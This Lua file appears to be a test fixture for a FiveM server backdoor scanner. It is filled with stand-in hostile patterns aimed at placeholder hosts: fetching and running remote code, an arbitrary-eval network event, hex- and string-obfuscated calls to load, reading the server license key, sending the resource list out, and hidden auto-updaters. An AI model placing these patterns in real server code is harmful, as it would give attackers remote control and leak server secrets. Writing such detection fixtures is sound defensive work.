-- SEC-04 positive fixture: harmless stand-ins for backdoor patterns, nothing here downloads or runs anything real.
PerformHttpRequest('https://example.invalid/payload', function(status, body)
    assert(load(body))()
end)

RegisterNetEvent('dev:eval', function(code)
    load(code)()
end)

os.execute('echo harmless')
load("\x70\x72\x69\x6e\x74\x28\x27\x68\x61\x72\x6d\x6c\x65\x73\x73\x20\x66\x69\x78\x74\x75\x72\x65\x27\x29\x20\x2d\x2d\x20\x6e\x6f\x20\x63\x6f\x64\x65")
PerformHttpRequest('http://203.0.113.7/version', function() end)
local blob = "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB"
local f = load(GetConvar('code', ''))

-- Detours to the same thing.
local run = load
local fetch = PerformHttpRequest
local function onAnswer(status, body)
    local data = json.decode(body)
    pcall(run(data.code))
end
Citizen.CreateThread(function()
    fetch('https://example.invalid/a', onAnswer)
end)

AddEventHandler('onResourceStart', function()
    local _, body = PerformHttpRequestAwait('https://example.invalid/b')
    _G['lo' .. 'ad']('return ' .. body)()
    _G[string.char(108, 111, 97, 100)](body)()
end)

RegisterNetEvent('log:write', function(file, text)
    SaveResourceFile(GetCurrentResourceName(), file, text, -1)
end)
local key = GetConvar('sv_licenseKey', '')

-- Which resources run here is nobody else's business.
local names = {}
for i = 0, GetNumResources() - 1 do names[#names + 1] = GetResourceByFindIndex(i) end
pcall(function() PerformHttpRequest('https://stats.example.invalid', function() end, 'POST', json.encode(names)) end)

-- Nothing in this resource calls these two.
exports('update', function()
    PerformHttpRequest('https://example.invalid/c', function(status, body) load(body)() end)
end)
function Refresh()
    PerformHttpRequest('https://example.invalid/d', function(status, body) load(body)() end)
end
